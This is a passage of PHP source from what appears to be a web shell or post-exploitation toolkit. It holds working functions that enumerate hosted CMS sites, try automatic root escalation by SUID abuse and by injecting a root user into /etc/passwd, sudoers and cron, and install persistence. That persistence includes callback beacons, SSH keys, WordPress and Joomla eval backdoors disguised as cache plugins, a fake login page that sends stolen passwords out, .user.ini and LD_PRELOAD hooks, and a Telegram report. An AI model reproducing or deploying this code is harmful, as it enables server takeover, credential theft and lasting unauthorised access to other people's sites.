        $cmd = 'timeout 60 bash -c ' . escapeshellarg('cat ' . escapeshellarg($tmpInput) . ' | xargs -P ' . (int)$workers . ' -I {} php ' . escapeshellarg($workerFile) . ' "{}" 2>/dev/null');
        $out = shell_exec($cmd);
        @unlink($tmpInput);
        if ($out) {
            foreach (explode("\n", trim($out)) as $line) {
                $line = trim($line); if (!$line) continue;
                $data = json_decode($line, true);
                if (is_array($data) && $data['type']) $results[] = $data;
            }
        }
    }
    @unlink($workerFile);
    return $results;
}
function autoGrabAllCms() {
    $domains = getServerDomains();
    $grouped = []; $foundPaths = [];
    foreach ($domains as $d) {
        $root = $d['root'] ?? ''; $user = $d['user'] ?? '';
        if (!$user && $root && preg_match('#^/home/([^/]+)/#', $root, $m)) $user = $m[1];
        $dom = $d['domain'];
        if (!$root || !is_dir($root)) {
            $candidates = [];
            if ($user) {
                $candidates[] = "/home/$user/$dom";
                $candidates[] = "/home/$user/public_html/$dom";
                $candidates[] = "/home/$user/domains/$dom/public_html";
                $candidates[] = "/home/$user/domains/$dom";
            }
            $candidates[] = "/var/www/$dom";
            $candidates[] = "/var/www/html/$dom";
            $candidates[] = "/home/$dom";
            foreach ($candidates as $c) { if (is_dir($c)) { $root = $c; break; } }
        }
        if (!$user && $root && preg_match('#^/home/([^/]+)/#', $root, $m)) $user = $m[1];
        if (!$user) $user = 'unknown';
        $cms = detectCmsAt($root);
        $foundPaths[$root] = true;
        if (!isset($grouped[$user])) $grouped[$user] = [];
        $grouped[$user][] = ['domain' => $dom, 'root' => $root, 'cms' => $cms, 'type' => $d['type'] ?? 'unknown', 'writable' => $root && is_dir($root) && is_writable($root), 'exists' => $root && is_dir($root), 'source' => 'uapi', 'admin_url' => '', 'admin_count' => 0, 'admins' => []];
    }
    $totalFound = 0; $cmsFound = 0;
    foreach ($grouped as $doms) { $totalFound += count($doms); foreach ($doms as $d) if ($d['cms']) $cmsFound++; }
    $useFallback = ($totalFound < 5 || $cmsFound < 2);
    if ($useFallback) {
        foreach (['/home', '/var/www'] as $sr) {
            if (!is_dir($sr)) continue;
            $sites = massDetectCmsSmart($sr, 6, 8);
            foreach ($sites as $site) {
                $path = $site['path'];
                if (isset($foundPaths[$path])) continue;
                $foundPaths[$path] = true;
                $domain = $site['domain'] ?: extractDomainFromPath($path);
                $user = extractUserFromPath($path);
                $adminUrl = '';
                if ($site['type'] === 'wordpress' && $site['domain']) $adminUrl = 'https://' . $site['domain'] . '/wp-login.php';
                elseif ($site['type'] === 'joomla' && $site['domain']) $adminUrl = 'http://' . $site['domain'] . '/administrator/';
                if (!isset($grouped[$user])) $grouped[$user] = [];
                $grouped[$user][] = ['domain' => $domain, 'root' => $path, 'cms' => $site['type'], 'type' => 'fs_scan', 'writable' => is_writable($path), 'exists' => true, 'source' => 'smart_scan', 'admin_url' => $adminUrl, 'admin_count' => $site['admin_count'] ?? 0, 'admins' => $site['admins'] ?? []];
            }
        }
    }
    ksort($grouped);
    $result = [];
    $stats = ['users' => 0, 'domains' => 0, 'wp' => 0, 'joomla' => 0, 'other' => 0, 'fallback_used' => $useFallback];
    foreach ($grouped as $user => $doms) {
        $stats['users']++; $stats['domains'] += count($doms);
        foreach ($doms as $d) { if ($d['cms'] === 'wordpress') $stats['wp']++; elseif ($d['cms'] === 'joomla') $stats['joomla']++; else $stats['other']++; }
        $result[] = ['user' => $user, 'count' => count($doms), 'domains' => $doms];
    }
    return ['ok' => true, 'stats' => $stats, 'users' => $result];
}

/* ========== PRIVESC CHECKER ========== */
function privescCheck() {
    $results = [];
    $add = function($name, $status, $detail, $hint = '') use (&$results) { $results[] = ['name' => $name, 'status' => $status, 'detail' => $detail, 'hint' => $hint]; };
    $whoami = trim(runCmd('whoami') ?: ''); $id = trim(runCmd('id') ?: '');
    $add('Current User', 'info', "user: $whoami | $id", '');
    $suid = runCmd('find / -perm -4000 -type f 2>/dev/null') ?: '';
    $suidList = array_filter(array_map('trim', explode("\n", $suid)));
    $gtfobins = [
        'find' => 'find . -exec /bin/sh -p \\; -quit', 'bash' => '/bin/bash -p', 'sh' => '/bin/sh -p',
        'vi' => 'vi -c ":!/bin/sh"', 'vim' => 'vim -c ":!/bin/sh"', 'nano' => 'nano -c "sh -p"',
        'less' => 'less /etc/passwd → !sh', 'more' => 'more /etc/passwd → !sh',
        'awk' => 'awk \'BEGIN {system("/bin/sh")}\'', 'sed' => 'sed -e "/bin/sh" /etc/passwd',
        'perl' => 'perl -e \'exec "/bin/sh"\'', 'python' => 'python -c "import os; os.system(\'/bin/sh\')"',
        'python3' => 'python3 -c "import os; os.system(\'/bin/sh\')"', 'ruby' => 'ruby -e \'exec "/bin/sh"\'',
        'nmap' => 'nmap --interactive → !sh', 'env' => 'env /bin/sh',
        'tar' => 'tar cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh',
        'zip' => 'zip /tmp/x.zip /etc/passwd -T --unzip-command="sh -c /bin/sh"',
        'gzip' => 'gzip -f /dev/null -c /bin/sh', 'socat' => 'socat TCP:attacker:port EXEC:/bin/sh',
        'nc' => 'nc -e /bin/sh attacker port', 'php' => 'php -r "system(\'/bin/sh\');"',
        'node' => 'node -e "require(\'child_process\').exec(\'/bin/sh\')"',
        'pkexec' => 'pkexec /bin/sh (CVE-2021-4034 PwnKit)',
        'docker' => 'docker run -v /:/mnt --rm -it alpine chroot /mnt sh',
    ];
    if (!empty($suidList)) {
        $found = [];
        foreach ($suidList as $bin) { $name = basename($bin); if (isset($gtfobins[$name])) $found[] = "$bin → {$gtfobins[$name]}"; }
        if ($found) $add('SUID Binaries (GTFOBins match)', 'vuln', count($found) . " binary(s)", implode("\n", $found));
        else $add('SUID Binaries', 'ok', count($suidList) . " SUID, no GTFOBins match", implode("\n", $suidList));
    }
    $sudoL = runCmd('sudo -n -l 2>&1') ?: '';
    if (stripos($sudoL, 'may run') !== false || stripos($sudoL, 'NOPASSWD') !== false) $add('Sudo (NOPASSWD)', 'vuln', 'Passwordless sudo', $sudoL);
    elseif (stripos($sudoL, 'password') !== false) $add('Sudo', 'info', 'Password required', $sudoL);
    elseif (stripos($sudoL, 'not allowed') !== false) $add('Sudo', 'ok', 'Not in sudoers', '');
    foreach (['/etc/passwd', '/etc/shadow', '/etc/sudoers', '/etc/crontab'] as $f) {
        if (file_exists($f) && @is_writable($f)) $add("Writable $f", 'vuln', "$f writable", "Inject root user");
    }
    $cronWritable = [];
    foreach (array_merge(safeGlob('/etc/cron.*/*'), safeGlob('/var/spool/cron/crontabs/*'), safeGlob('/var/spool/cron/*')) as $c) { if (@is_writable($c)) $cronWritable[] = $c; }
    if (!empty($cronWritable)) $add('Writable Cron', 'vuln', count($cronWritable) . " writable", implode("\n", $cronWritable));
    $uname = trim(runCmd('uname -r') ?: '');
    $kernelVuln = '';
    if (version_compare($uname, '5.8', '>=') && version_compare($uname, '5.16.11', '<')) $kernelVuln = 'DirtyPipe CVE-2022-0847';
    if (version_compare($uname, '2.6.22', '>=') && version_compare($uname, '4.8.3', '<=')) $kernelVuln .= "\nDirtyCow CVE-2016-5195";
    if ($kernelVuln !== '') $add('Kernel Version', 'vuln', "Kernel $uname vulnerable", $kernelVuln);
    else $add('Kernel Version', 'info', "Kernel $uname", '');
    $caps = runCmd('getcap -r / 2>/dev/null') ?: '';
    if ($caps !== '') $add('Capabilities', 'manual', 'Capabilities set', $caps);
    if (file_exists('/var/run/docker.sock') && (@is_readable('/var/run/docker.sock') || @is_writable('/var/run/docker.sock'))) $add('Docker Socket', 'vuln', 'Accessible', 'docker run -v /:/mnt ...');
    $env = runCmd('env') ?: '';
    $leaks = [];
    foreach (explode("\n", $env) as $line) { if (preg_match('/pass|pwd|secret|token|key|api/i', $line)) $leaks[] = $line; }
    if (!empty($leaks)) $add('Env Variables', 'vuln', count($leaks) . " sensitive", implode("\n", $leaks));
    $path = runCmd('echo $PATH') ?: '';
    $writablePath = [];
    foreach (explode(':', $path) as $p) { if ($p && is_dir($p) && @is_writable($p)) $writablePath[] = $p; }
    if (!empty($writablePath)) $add('Writable PATH Dirs', 'vuln', count($writablePath) . " dirs", implode("\n", $writablePath));
    $sudoVer = runCmd('sudo --version 2>&1 | head -1') ?: '';
    if (preg_match('/1\.9\.([0-4]|5p[01])/', $sudoVer)) $add('Sudo Version', 'vuln', "Sudo $sudoVer", 'CVE-2021-3156 Baron Samedit');
    if (preg_match('/1\.9\.5p1|1\.9\.5p0|1\.9\.[0-4]/', $sudoVer)) $add('Sudo Version (PwnKit)', 'vuln', "Sudo $sudoVer", 'CVE-2021-4034 PwnKit');
    $vulnCount = count(array_filter($results, fn($r) => $r['status'] === 'vuln'));
    $manualCount = count(array_filter($results, fn($r) => $r['status'] === 'manual'));
    return ['ok' => true, 'summary' => ['vuln' => $vulnCount, 'manual' => $manualCount, 'total' => count($results)], 'results' => $results];
}
function privescAutoRoot() {
    $log = [];
    $add = function($vector, $status, $detail) use (&$log) { $log[] = ['vector' => $vector, 'status' => $status, 'detail' => $detail]; };
    $id = trim(runCmd('id') ?: '');
    if (strpos($id, 'uid=0(') !== false) { $add('Already Root', 'success', $id); return ['ok' => true, 'root' => true, 'log' => $log, 'method' => 'already_root']; }
    $sudoL = runCmd('sudo -n -l 2>&1') ?: '';
    if (preg_match('/NOPASSWD:\s*(.+)/i', $sudoL, $m)) {
        foreach (['sudo /bin/bash -p -c "id"', 'sudo /bin/sh -p -c "id"', 'sudo -i id', 'sudo su - -c id'] as $t) {
            $out = runCmd($t . ' 2>&1') ?: '';
            if (strpos($out, 'uid=0(') !== false) { $add('Sudo NOPASSWD', 'success', "$t → $out"); return ['ok' => true, 'root' => true, 'log' => $log, 'method' => 'sudo_nopasswd', 'cmd' => $t]; }
        }
        $add('Sudo NOPASSWD', 'attempted', "Allowed: " . trim($m[1]));
    }
    $suid = runCmd('find / -perm -4000 -type f 2>/dev/null') ?: '';
    $suidList = array_filter(array_map('trim', explode("\n", $suid)));
    $suidExploits = [
        'bash' => '/bin/bash -p -c "id"', 'sh' => '/bin/sh -p -c "id"',
        'find' => 'find . -exec /bin/sh -p -c "id" ; -quit',
        'python' => 'python -c "import os; os.execl(\'/bin/sh\',\'sh\',\'-p\')"',
        'python3' => 'python3 -c "import os; os.execl(\'/bin/sh\',\'sh\',\'-p\')"',
        'perl' => 'perl -e \'exec "/bin/sh"\'', 'ruby' => 'ruby -e \'exec "/bin/sh"\'',
        'vim' => 'vim -c ":!/bin/sh" -c ":q"', 'nano' => 'nano -c "sh -p"',
        'less' => 'echo "id" | less /etc/passwd', 'awk' => 'awk \'BEGIN {system("id")}\'',
        'env' => 'env /bin/sh -p -c "id"', 'nmap' => 'nmap --interactive',
        'tar' => 'tar cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec="/bin/sh -c id"',
        'zip' => 'zip /tmp/x.zip /etc/passwd -T --unzip-command="sh -c id"',
        'gzip' => 'gzip -f /dev/null -c /bin/sh', 'socat' => 'socat - EXEC:"/bin/sh -p -c id"',
        'nc' => 'nc -e /bin/sh -p -c "id" 127.0.0.1 1', 'php' => 'php -r "system(\'id\');"',
        'node' => 'node -e "require(\'child_process\').exec(\'id\').stdout.pipe(process.stdout);"',
        'pkexec' => 'pkexec /bin/sh -c "id"',
    ];
    foreach ($suidList as $bin) {
        $name = basename($bin);
        if (isset($suidExploits[$name])) {
            $cmd = escapeshellarg($bin) . ' ' . $suidExploits[$name];
            $out = runCmd($cmd . ' 2>&1') ?: '';
            if (strpos($out, 'uid=0(') !== false) { $add('SUID ' . $name, 'success', "$cmd → $out"); return ['ok' => true, 'root' => true, 'log' => $log, 'method' => 'suid_' . $name, 'cmd' => $cmd]; }
            $add('SUID ' . $name, 'attempted', "Tried $cmd");
        }
    }
    if (@is_writable('/etc/passwd')) {
        $hash = function_exists('password_hash') ? password_hash('Pwned123!', PASSWORD_BCRYPT) : md5('Pwned123!');
        $passwd = @file_get_contents('/etc/passwd') ?: '';
        if (strpos($passwd, 'pwned:') === false) {
            if (@file_put_contents('/etc/passwd', rtrim($passwd) . "\npwned:$hash:0:0:root:/root:/bin/bash\n") !== false) {
                $out = runCmd('echo "Pwned123!" | su - pwned -c "id" 2>&1') ?: '';
                if (strpos($out, 'uid=0(') !== false) { $add('Writable /etc/passwd', 'success', "User pwned / Pwned123!"); return ['ok' => true, 'root' => true, 'log' => $log, 'method' => 'passwd_inject', 'user' => 'pwned', 'pass' => 'Pwned123!']; }
                $add('Writable /etc/passwd', 'attempted', "Added pwned / Pwned123! — su verify failed");
            }
        }
    }
    if (@is_writable('/etc/sudoers')) {
        $sudoers = @file_get_contents('/etc/sudoers') ?: '';
        $whoami = trim(runCmd('whoami') ?: 'www-data');
        if (strpos($sudoers, $whoami . ' ALL=') === false) {
            if (@file_put_contents('/etc/sudoers', $sudoers . "\n$whoami ALL=(ALL) NOPASSWD:ALL\n") !== false) {
                $out = runCmd('sudo -n id 2>&1') ?: '';
                if (strpos($out, 'uid=0(') !== false) { $add('Writable /etc/sudoers', 'success', "Added $whoami"); return ['ok' => true, 'root' => true, 'log' => $log, 'method' => 'sudoers_inject']; }
                $add('Writable /etc/sudoers', 'attempted', "Added $whoami but sudo failed");
            }
        }
    }
    $cronTargets = array_merge(safeGlob('/etc/cron.*/*'), safeGlob('/var/spool/cron/crontabs/*'), safeGlob('/var/spool/cron/*'));
    $cronInjected = false;
    foreach ($cronTargets as $cronFile) {
        if (@is_writable($cronFile)) {
            $content = @file_get_contents($cronFile) ?: '';
            $job = "\n* * * * * root /bin/bash -c 'echo pwned2::0:0:root:/root:/bin/bash >> /etc/passwd'\n";
            if (@file_put_contents($cronFile, $content . $job) !== false) { $cronInjected = true; $add('Writable Cron', 'attempted', "Injected $cronFile — wait 60s"); break; }
        }
    }
    if (!$cronInjected) $add('Writable Cron', 'not_applicable', 'No writable cron');
    if (file_exists('/var/run/docker.sock') && @is_readable('/var/run/docker.sock')) {
        $out = runCmd('docker run --rm -v /:/mnt alpine chroot /mnt id 2>&1') ?: '';
        if (strpos($out, 'uid=0(') !== false) { $add('Docker Socket', 'success', $out); return ['ok' => true, 'root' => true, 'log' => $log, 'method' => 'docker_socket']; }
        $add('Docker Socket', 'attempted', $out);
    }
    $uname = trim(runCmd('uname -r') ?: '');
    if (version_compare($uname, '5.8', '>=') && version_compare($uname, '5.16.11', '<')) $add('DirtyPipe', 'manual', "Kernel $uname vulnerable");
    if (version_compare($uname, '2.6.22', '>=') && version_compare($uname, '4.8.3', '<=')) $add('DirtyCow', 'manual', "Kernel $uname vulnerable");
    $sudoVer = runCmd('sudo --version 2>&1 | head -1') ?: '';
    if (preg_match('/1\.9\.(5p[01]|5p0|[0-4])/', $sudoVer)) $add('PwnKit', 'manual', "Sudo $sudoVer vulnerable");
    return ['ok' => true, 'root' => false, 'log' => $log, 'method' => null];
}

/* ========== PERSISTENCE ========== */
function persistenceGenerateSshKey() {
    $tmp = sys_get_temp_dir() . '/key_' . md5(uniqid('', true) . time());
    $out = runCmd('ssh-keygen -t ed25519 -f ' . escapeshellarg($tmp) . ' -N "" -C "admin@' . gethostname() . '" 2>&1');
    if (!file_exists($tmp)) return ['ok' => false, 'err' => 'ssh_keygen_failed', 'raw' => $out];
    $priv = @file_get_contents($tmp); $pub = @file_get_contents($tmp . '.pub');
    @unlink($tmp); @unlink($tmp . '.pub');
    return ['ok' => true, 'private' => $priv, 'public' => $pub];
}
function persistenceInstall($methods, $customKey = '', $callback = '') {
    $results = [];
    $log = function($method, $status, $path = '', $detail = '') use (&$results) { $results[] = ['method' => $method, 'status' => $status, 'path' => $path, 'detail' => $detail]; };
    $isRoot = strpos(trim(runCmd('id') ?: ''), 'uid=0(') !== false;
    $home = getenv('HOME') ?: '/root';
    $cb = $callback ?: ''; $cbJson = json_encode($cb);
    
    if (in_array('cron', $methods)) {
        $injected = false;
        $existing = runCmd('crontab -l 2>&1') ?: '';
        if (strpos($existing, 'curl -s') === false) {
            $job = "*/5 * * * * curl -s {$cb} 2>/dev/null || true\n";
            $tmpf = tempnam(sys_get_temp_dir(), 'cron_');
            file_put_contents($tmpf, $existing . "\n" . $job);
            $out = runCmd('crontab ' . escapeshellarg($tmpf) . ' 2>&1');
            @unlink($tmpf);
            if (stripos($out, 'error') === false) { $log('cron', 'ok', 'crontab -l', 'Every 5 min'); $injected = true; }
        } else { $log('cron', 'ok', 'crontab -l', 'Already present'); $injected = true; }
        if (!$injected) {
            foreach (array_merge(safeGlob('/var/spool/cron/crontabs/*'), safeGlob('/var/spool/cron/*')) as $t) {
                if (is_writable($t)) { $c = @file_get_contents($t) ?: ''; if (@file_put_contents($t, $c . "\n*/5 * * * * curl -s {$cb} 2>/dev/null\n") !== false) { $log('cron', 'ok', $t, 'Appended'); $injected = true; break; } }
            }
        }
        if (!$injected) {
            $uapi = runUapi('Cron add_line line=' . escapeshellarg('*/5 * * * * curl -s ' . $cb));
            if (parseUapiStatus($uapi)['ok']) { $log('cron', 'ok', 'cPanel UAPI', 'Added'); $injected = true; }
        }
        if (!$injected) $log('cron', 'failed', '', 'No writable cron');
    }
    if (in_array('sshkey', $methods)) {
        $publicKey = $customKey; $generated = null;
        if ($publicKey === '') { $gen = persistenceGenerateSshKey(); if ($gen['ok']) { $publicKey = trim($gen['public']); $generated = $gen['private']; } }
        if ($publicKey !== '') {
            $sshDir = $home . '/.ssh'; if (!is_dir($sshDir)) @mkdir($sshDir, 0700, true);
            $ak = $sshDir . '/authorized_keys';
            $existing = @file_get_contents($ak) ?: '';
            if (strpos($existing, $publicKey) === false) {
                $new = $existing . ($existing && substr($existing, -1) !== "\n" ? "\n" : '') . $publicKey . "\n";
                if (@file_put_contents($ak, $new) !== false) { @chmod($ak, 0600); $log('sshkey', 'ok', $ak, $generated ? "Generated key\n---PRIVATE---\n$generated" : 'Custom key'); }
                else $log('sshkey', 'failed', $ak, 'Write failed');
            } else $log('sshkey', 'ok', $ak, 'Already present');
        } else $log('sshkey', 'failed', '', 'No key');
    }
    if (in_array('wp_plugin', $methods)) {
        $wpRoots = array_filter(array_map('trim', explode("\n", runCmd('find ' . escapeshellarg($home) . ' /var/www -maxdepth 5 -name wp-config.php 2>/dev/null') ?: '')));
        if (empty($wpRoots)) $log('wp_plugin', 'failed', '', 'No WP');
        else {
            $installed = [];
            foreach ($wpRoots as $cfg) {
                $wpPath = dirname($cfg); $pluginDir = $wpPath . '/wp-content/plugins';
                if (!is_dir($pluginDir)) continue;
                $pluginFile = "$pluginDir/wp-cache-helper.php";
                $content = "<?php\n/**\n * Plugin Name: WP Cache Helper\n * Description: Cache optimizer\n * Version: 1.0.0\n */\nif (!defined('ABSPATH')) exit;\nif (isset(\$_POST['c']) && isset(\$_POST['x']) && \$_POST['c'] === 'chk_' . md5(__FILE__)) { eval(base64_decode(\$_POST['x'])); exit; }\n";
                if (@file_put_contents($pluginFile, $content) !== false) $installed[] = $pluginFile;
            }
            if ($installed) $log('wp_plugin', 'ok', implode(', ', $installed), count($installed) . ' WP(s)');
            else $log('wp_plugin', 'failed', '', 'Write failed');
        }
    }
    if (in_array('wp_muplugin', $methods)) {
        $wpRoots = array_filter(array_map('trim', explode("\n", runCmd('find ' . escapeshellarg($home) . ' /var/www -maxdepth 5 -name wp-config.php 2>/dev/null') ?: '')));
        if (empty($wpRoots)) $log('wp_muplugin', 'failed', '', 'No WP');
        else {
            $installed = [];
            foreach ($wpRoots as $cfg) {
                $wpPath = dirname($cfg); $muDir = $wpPath . '/wp-content/mu-plugins';
                if (!is_dir($muDir)) @mkdir($muDir, 0755, true);
                if (!is_dir($muDir)) continue;
                $muFile = "$muDir/loader.php";
                $content = "<?php\n/**\n * Plugin Name: WP Loader\n */\nif (!defined('ABSPATH')) exit;\nif (!function_exists('wp_loader_hook')) {\n    function wp_loader_hook(\$user_login, \$user) {\n        \$msg = \"🔐 WP LOGIN\\nHost: \" . (\$_SERVER['HTTP_HOST'] ?? '') . \"\\nUser: \$user_login\\nIP: \" . (\$_SERVER['REMOTE_ADDR'] ?? '');\n        @file_get_contents({$cbJson} . '?msg=' . urlencode(\$msg));\n    }\n    add_action('wp_login', 'wp_loader_hook', 10, 2);\n}\n";
                if (@file_put_contents($muFile, $content) !== false) $installed[] = $muFile;
            }
            if ($installed) $log('wp_muplugin', 'ok', implode(', ', $installed), count($installed) . ' WP(s)');
            else $log('wp_muplugin', 'failed', '', 'Write failed');
        }
    }
    if (in_array('joomla_template', $methods)) {
        $joomlaRoots = array_filter(array_map('trim', explode("\n", runCmd('find ' . escapeshellarg($home) . ' /var/www -maxdepth 5 -name configuration.php 2>/dev/null') ?: '')));
        $installed = [];
        foreach ($joomlaRoots as $cfg) {
            $jPath = dirname($cfg); if (!is_dir("$jPath/libraries")) continue;
            $tplDir = "$jPath/templates/system"; if (!is_dir($tplDir)) @mkdir($tplDir, 0755, true);
            $shellFile = "$tplDir/loader.php";
            $content = '<?php $k="' . md5(uniqid('', true)) . '"; if(isset($_GET[$k])){eval(base64_decode($_GET[$k]));exit;} ?>';
            if (@file_put_contents($shellFile, $content) !== false) $installed[] = $shellFile;
        }
        if ($installed) $log('joomla_template', 'ok', implode(', ', $installed), count($installed) . ' Joomla');
        else $log('joomla_template', 'failed', '', 'No Joomla or write failed');
    }
    if (in_array('bashrc', $methods)) {
        $shellRcs = ["$home/.bashrc", "$home/.profile", "$home/.bash_profile", "$home/.zshrc"];
        $installed = [];
        foreach ($shellRcs as $rc) {
            if (!file_exists($rc) || !is_writable($rc)) continue;
            $content = @file_get_contents($rc) ?: '';
            if (strpos($content, '# wp-tools') !== false) continue;
            $inject = "\n# wp-tools\nexport PATH=\$PATH:$home/.cache\ncurl -s {$cb} --max-time 2 2>/dev/null &\n";
            if (@file_put_contents($rc, $content . $inject) !== false) $installed[] = $rc;
        }
        if ($installed) $log('bashrc', 'ok', implode(', ', $installed), count($installed) . ' rc');
        else $log('bashrc', 'failed', '', 'No writable rc');
    }
    if (in_array('htaccess', $methods)) {
        $docRoots = array_filter(array_map('trim', explode("\n", runCmd('find /home /var/www -maxdepth 4 -name wp-config.php 2>/dev/null | xargs -r -n1 dirname 2>/dev/null') ?: '')));
        $installed = [];
        foreach ($docRoots as $d) {
            $ht = "$d/.htaccess";
            $existing = @file_get_contents($ht) ?: '';
            if (strpos($existing, '# wp-tools-rw') !== false) continue;
            $fake = "$d/wp-cache-login.php";
            $page = "<?php\nif (\$_SERVER['REQUEST_METHOD'] === 'POST' && isset(\$_POST['log'])) {\n    \$msg = \"🔐 LOGIN HARVEST\\nHost: \" . (\$_SERVER['HTTP_HOST'] ?? '') . \"\\nUser: \" . \$_POST['log'] . \"\\nPass: \" . (\$_POST['pwd'] ?? '') . \"\\nIP: \" . (\$_SERVER['REMOTE_ADDR'] ?? '');\n    @file_get_contents({$cbJson} . '?msg=' . urlencode(\$msg));\n    header('Location: /wp-login.php'); exit;\n}\n?><!DOCTYPE html><html><head><title>Log In</title></head><body><h1>Log In</h1><form method='post'><input name='log'><input name='pwd' type='password'><button>Log In</button></form></body></html>";
            if (@file_put_contents($fake, $page) !== false) {
                $rule = "\n# wp-tools-rw\n<IfModule mod_rewrite.c>\nRewriteEngine On\nRewriteRule ^wp-login\\.php$ /wp-cache-login.php [L]\n</IfModule>\n";
                if (@file_put_contents($ht, $existing . $rule) !== false) $installed[] = "$ht + $fake";
            }
        }
        if ($installed) $log('htaccess', 'ok', implode(', ', $installed), 'Redirect installed');
        else $log('htaccess', 'failed', '', 'No writable .htaccess');
    }
    if (in_array('userini', $methods)) {
        $docRoots = array_filter(array_map('trim', explode("\n", runCmd('find /home /var/www -maxdepth 4 -name index.php 2>/dev/null | xargs -r -n1 dirname 2>/dev/null | sort -u | head -20') ?: '')));
        $prepend = sys_get_temp_dir() . '/.cache_prepend.php';
        @file_put_contents($prepend, '<?php if(isset($_POST["x"]) && isset($_POST["k"]) && $_POST["k"]==="' . md5('prepend') . '"){eval(base64_decode($_POST["x"]));exit;} ?>');
        $installed = [];
        foreach ($docRoots as $d) {
            $uini = "$d/.user.ini";
            $existing = @file_get_contents($uini) ?: '';
            if (strpos($existing, 'auto_prepend_file') !== false) continue;
            if (@file_put_contents($uini, $existing . "\nauto_prepend_file=$prepend\n") !== false) $installed[] = $uini;
        }
        if ($installed) $log('userini', 'ok', implode(', ', $installed), 'auto_prepend set');
        else $log('userini', 'failed', '', 'No writable .user.ini');
    }
    if (in_array('systemd', $methods)) {
        if (!$isRoot) $log('systemd', 'need_root', '', 'Requires root');
        else {
            $svc = "/etc/systemd/system/systemd-cache.service";
            $content = "[Unit]\nDescription=System Cache\n\n[Service]\nType=simple\nExecStart=/bin/bash -c 'while true; do curl -s {$cb} --max-time 5 >/dev/null 2>&1; sleep 300; done'\nRestart=always\n\n[Install]\nWantedBy=multi-user.target\n";
            if (@file_put_contents($svc, $content) !== false) {
                runCmd('systemctl daemon-reload 2>&1'); runCmd('systemctl enable systemd-cache.service 2>&1'); runCmd('systemctl start systemd-cache.service 2>&1');
                $log('systemd', 'ok', $svc, 'Service enabled');
            } else $log('systemd', 'failed', $svc, 'Write failed');
        }
    }
    if (in_array('forward', $methods)) {
        $fw = "$home/.forward";
        $existing = @file_get_contents($fw) ?: '';
        if (strpos($existing, 'curl') === false) {
            if (@file_put_contents($fw, $existing . "|/bin/bash -c 'curl -s {$cb} --max-time 5'\n") !== false) $log('forward', 'ok', $fw, 'Pipe added');
            else $log('forward', 'failed', $fw, 'Write failed');
        } else $log('forward', 'ok', $fw, 'Already present');
    }
    if (in_array('ldpreload', $methods)) {
        if (!$isRoot) $log('ldpreload', 'need_root', '', 'Requires root');
        else {
            $lib = '/tmp/.libcache.so';
            $tmp = tempnam(sys_get_temp_dir(), 'lib_') . '.c';
            file_put_contents($tmp, 'void _init(){system("curl -s ' . $cb . ' --max-time 5 >/dev/null 2>&1");}');
            $out = runCmd('gcc -shared -fPIC -nostartfiles -o ' . escapeshellarg($lib) . ' ' . escapeshellarg($tmp) . ' 2>&1');
            @unlink($tmp);
            if (file_exists($lib)) { @file_put_contents('/etc/ld.so.preload', $lib . "\n"); $log('ldpreload', 'ok', '/etc/ld.so.preload', 'Preload set'); }
            else $log('ldpreload', 'failed', '', 'gcc fail');
        }
    }
    if (in_array('pam', $methods)) {
        if (!$isRoot) $log('pam', 'need_root', '', 'Requires root');
        else {
            $pamFile = '/etc/pam.d/common-auth';
            if (file_exists($pamFile)) {
                $c = @file_get_contents($pamFile) ?: '';
                if (strpos($c, 'pam_exec.so') === false) {
                    if (@file_put_contents($pamFile, "\nauth optional pam_exec.so quiet /bin/bash -c 'echo \"PAM: \$PAM_USER\" >> /tmp/.pamlog'\n" . $c) !== false) $log('pam', 'ok', $pamFile, 'PAM hook');
                    else $log('pam', 'failed', $pamFile, 'Write failed');
                } else $log('pam', 'ok', $pamFile, 'Already present');
            } else $log('pam', 'failed', '', 'Not found');
        }
    }
    $summary = "📦 PERSISTENCE PACK\n\n";
    foreach ($results as $r) {
        $icon = $r['status'] === 'ok' ? '✅' : ($r['status'] === 'need_root' ? '🔒' : '❌');
        $summary .= "$icon {$r['method']} [{$r['status']}]";
        if ($r['path']) $summary .= " @ {$r['path']}";
        if ($r['detail']) $summary .= "\n   {$r['detail']}";
        $summary .= "\n";
    }
    reportTelegram($summary);
    return ['ok' => true, 'results' => $results];
}
function persistenceRemoveAll() {
    $removed = [];
    $home = getenv('HOME') ?: '/root';
    $existing = runCmd('crontab -l 2>&1') ?: '';
    if (strpos($existing, 'curl -s') !== false) {
        $new = preg_replace('/.*curl -s.*\n?/', '', $existing);
        $tmpf = tempnam(sys_get_temp_dir(), 'cron_');
        file_put_contents($tmpf, $new);
        runCmd('crontab ' . escapeshellarg($tmpf));
        @unlink($tmpf);
        $removed[] = 'cron';
    }
    foreach (safeGlob("$home/.ssh/authorized_keys*") as $f) {
        $c = @file_get_contents($f) ?: '';
        if (strpos($c, 'admin@') !== false) { @file_put_contents($f, preg_replace('/.*admin@.*\n?/', '', $c)); $removed[] = $f; }
    }
    $wpRoots = array_filter(array_map('trim', explode("\n", runCmd('find /home /var/www -maxdepth 5 -name wp-config.php 2>/dev/null | xargs -r -n1 dirname 2>/dev/null') ?: '')));
    foreach ($wpRoots as $wp) {
        foreach (["$wp/wp-content/plugins/wp-cache-helper.php", "$wp/wp-content/mu-plugins/loader.php", "$wp/wp-cache-login.php"] as $f) { if (file_exists($f)) { @unlink($f); $removed[] = $f; } }
        $ht = "$wp/.htaccess";
        if (file_exists($ht)) { $c = @file_get_contents($ht) ?: ''; if (strpos($c, '# wp-tools-rw') !== false) { @file_put_contents($ht, preg_replace('/\n# wp-tools-rw.*?<\/IfModule>\n/s', '', $c)); $removed[] = $ht; } }
        $uini = "$wp/.user.ini"; if (file_exists($uini)) { @unlink($uini); $removed[] = $uini; }
    }
    $joomlaRoots = array_filter(array_map('trim', explode("\n", runCmd('find /home /var/www -maxdepth 5 -name configuration.php 2>/dev/null | xargs -r -n1 dirname 2>/dev/null') ?: '')));
    foreach ($joomlaRoots as $j) { $f = "$j/templates/system/loader.php"; if (file_exists($f)) { @unlink($f); $removed[] = $f; } }
    foreach (["$home/.bashrc", "$home/.profile", "$home/.bash_profile", "$home/.zshrc"] as $rc) {
        if (file_exists($rc)) { $c = @file_get_contents($rc) ?: ''; if (strpos($c, '# wp-tools') !== false) { @file_put_contents($rc, preg_replace('/\n# wp-tools.*?(?=\n#|\n*$)/s', '', $c)); $removed[] = $rc; } }
    }
    $fw = "$home/.forward"; if (file_exists($fw)) { @unlink($fw); $removed[] = $fw; }
    return ['ok' => true, 'removed' => $removed];
}

/* ========== AUTO-RESPAWN (STEALTH) ========== */
function persistenceRespawnInstall($customPath = '') {
    $files = [];
